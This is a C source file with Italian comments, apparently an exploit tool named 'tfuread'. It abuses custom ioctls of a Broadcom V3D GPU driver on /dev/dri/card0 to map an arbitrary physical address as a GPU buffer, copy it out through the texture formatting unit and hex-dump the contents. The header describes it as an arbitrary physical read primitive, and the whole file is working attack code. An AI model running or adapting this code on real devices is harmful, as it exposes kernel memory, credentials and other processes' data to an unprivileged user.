// tfuread.c - LETTURA fisica via TFU (NON distruttivo). DTIW3930 brcmv3d.
// create_ext(phys P) -> GPU VA; poi 64 copie TFU lineari da 64B (ext+off -> dst normale) = 1 pagina 4KB;
// legge il BO dst e dumpa. Arbitrary physical READ primitive.
// uso: tfuread <phys_hex> [npages]
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <ctype.h>
#include <sys/ioctl.h>
#include <sys/mman.h>

#define GMEM_ALLOCATE 0xC0186441u
#define GMEM_MAP      0xC0106442u
#define CREATE_EXT    0xC0286443u
#define GEM_CLOSE     0x40086409u
#define SUBMIT_TFU    0x40106449u
#define WAIT_JOBS     0x4028644Bu

static int fd;
static int alloc_bo(uint32_t size, uint32_t *handle, uint32_t *gpuva){
    uint32_t al[6]; memset(al,0,sizeof al); al[0]=size; al[1]=2; // wc
    int r=ioctl(fd,GMEM_ALLOCATE,al); *handle=al[2]; *gpuva=al[3]; return r<0?-errno:0;
}
static void* map_bo(uint32_t handle, uint32_t size){
    uint32_t mp[4]={handle,0,0,0};
    if(ioctl(fd,GMEM_MAP,mp)!=0) return MAP_FAILED;
    uint64_t off=*(uint64_t*)&mp[2];
    return mmap(0,size,PROT_READ|PROT_WRITE,MAP_SHARED,fd,(off_t)off);
}
// crea BO esterno su indirizzo fisico -> ritorna gpuva (hw_virt), handle
static int create_ext(uint64_t phys, uint32_t size, uint32_t *handle, uint32_t *gpuva){
    uint32_t we[10]; memset(we,0,sizeof we);
    we[0]=(uint32_t)phys; we[1]=(uint32_t)(phys>>32); we[2]=size; we[3]=0;
    we[8]=dup(fd); // fd valido qualsiasi
    int r=ioctl(fd,CREATE_EXT,we);
    *handle=we[4]; *gpuva=we[5];
    return r<0?-errno:0;
}
static uint32_t g_jobid=1;
// copia 64B lineari da GPU VA src a GPU VA dst
static int tfu_copy64(uint32_t src_va, uint32_t dst_va){
    uint32_t d[68]; memset(d,0,sizeof d);
    d[0]=g_jobid++; d[2]=3;
    d[54]=(16u<<9);           // ICFG: RASTER input, tex_type=16
    d[55]=src_va;             // IIA
    d[58]=8;                  // IIS (width*cpp/2 = 4*4/2)
    d[60]=dst_va | (6u<<3);   // IOA | UIF_NO_XOR
    d[61]=(4u<<16)|4u;        // IOS = 4x4
    struct { uint32_t count,pad; uint64_t ptr; } arg; arg.count=1; arg.pad=0; arg.ptr=(uint64_t)(uintptr_t)d;
    return ioctl(fd,SUBMIT_TFU,&arg)<0?-errno:0;
}
static void wait_all(uint32_t lastid){
    uint64_t jid=lastid;
    struct { uint32_t n1,p1; uint64_t a1; uint32_t n2,p2; uint64_t a2; uint32_t p3,to; } w;
    memset(&w,0,sizeof w); w.n1=1; w.a1=(uint64_t)(uintptr_t)&jid; w.to=2000;
    ioctl(fd,WAIT_JOBS,&w);
}

int main(int argc,char**argv){
    if(argc<2){ printf("uso: tfuread <phys_hex> [npages]\n"); return 1; }
    uint64_t phys=strtoull(argv[1],0,16);
    uint32_t npages=argc>2?strtoul(argv[2],0,0):1;
    fd=open("/dev/dri/card0",O_RDWR);
    if(fd<0){perror("open");return 1;}
    uint32_t hd,gd; if(alloc_bo(0x1000,&hd,&gd)){printf("alloc dst fail\n");return 1;}
    void*md=map_bo(hd,0x1000);
    if(md==MAP_FAILED){printf("map dst fail errno=%d\n",errno);return 1;}

    for(uint32_t pg=0; pg<npages; pg++){
        uint64_t P=phys+(uint64_t)pg*0x1000;
        uint32_t he,ge; int rc=create_ext(P,0x1000,&he,&ge);
        if(rc){ printf("[phys 0x%llx] create_ext FALLITO rc=%d\n",(unsigned long long)P,rc); continue; }
        memset(md,0,0x1000);
        for(uint32_t i=0;i<64;i++) tfu_copy64(ge+i*64, gd+i*64);
        wait_all(g_jobid-1);
        usleep(20*1000);
        // statistiche + dump righe non-zero
        unsigned char*b=(unsigned char*)md; uint32_t nz=0; for(int i=0;i<4096;i++) if(b[i])nz++;
        printf("=== phys 0x%llx  ext_gpuva=0x%x  byte_nonzero=%u/4096 ===\n",(unsigned long long)P,ge,nz);
        for(int off=0; off<4096; off+=16){
            int any=0; for(int j=0;j<16;j++) if(b[off+j]){any=1;break;}
            if(!any) continue;
            printf("  +%03x:",off);
            for(int j=0;j<16;j++) printf("%02x%s",b[off+j],(j==7)?" ":"");
            printf("  |");
            for(int j=0;j<16;j++){ unsigned char c=b[off+j]; putchar(isprint(c)?c:'.'); }
            printf("|\n");
        }
        uint32_t ce[2]={he,0}; ioctl(fd,GEM_CLOSE,ce);
    }
    munmap(md,0x1000); uint32_t cd[2]={hd,0}; ioctl(fd,GEM_CLOSE,cd); close(fd);
    return 0;
}
